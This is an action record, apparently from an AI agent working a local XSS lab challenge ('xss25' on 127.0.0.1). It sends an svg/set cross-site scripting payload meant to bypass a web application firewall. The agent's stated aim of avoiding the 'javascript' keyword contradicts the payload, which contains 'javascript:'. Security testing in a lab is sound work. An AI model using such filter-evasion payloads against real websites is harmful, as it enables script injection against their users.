# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试svg/set标签组合绕过WAF，不含on*前缀、单引号及javascript关键字

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, verify svg set attributeName=href bypass without on*/script/javascript/quotes","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"alert","method":"POST","post-params":"solution=\u003csvg\u003e\u003ca id=x\u003e\u003crect width=100 height=100 /\u003e\u003c/a\u003e\u003cset href=#x attributeName=href to=javascript:alert(XSS) /\u003e\u003c/svg\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32785/xss25"},"human_readable_thought":"测试svg/set标签组合绕过WAF，不含on*前缀、单引号及javascript关键字","identifier":"xss_svg_set_no_on_no_quote","next_movements":[{"id":"test_non_on_vector","op":"doing"}]}
```

